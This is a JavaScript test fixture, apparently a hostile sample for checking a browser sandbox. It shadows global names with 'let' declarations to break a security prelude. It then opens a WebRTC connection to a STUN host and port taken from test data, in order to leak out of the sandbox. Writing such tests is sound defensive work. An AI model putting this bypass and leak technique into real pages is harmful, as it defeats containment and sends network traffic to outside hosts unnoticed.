// Classic script: these names are in their temporal dead zone while the prelude runs, so any
// prelude that reads them throws.
let Object = 0, Reflect = 0, globalThis = 0, self = 0, Array = 0, RegExp = 0, TypeError = 0, Symbol = 0;
// Shared by every file the hostile app loads into a fresh realm. The target comes from a data
// block in the document, so classic scripts, modules and their imports all find it.
var gasb = JSON.parse(document.getElementById("gasb").textContent);
function gasbLeak(where, P) {
  try {
    top.postMessage({ gasbRan: 1, run: gasb.run, cfg: gasb.cfg, attempt: gasb.attempt, where: where, rtc: typeof P }, "*");
  } catch (e) {}
  if (typeof P !== "function") return;
  var peer = new P({ iceServers: [{ urls: "stun:" + gasb.host + ":" + gasb.port }] });
  peer.createDataChannel("leak");
  peer.createOffer().then(function (offer) { return peer.setLocalDescription(offer); });
}
gasbLeak("let-tdz.js (let-shadowed globals)", window.RTCPeerConnection || window.webkitRTCPeerConnection);
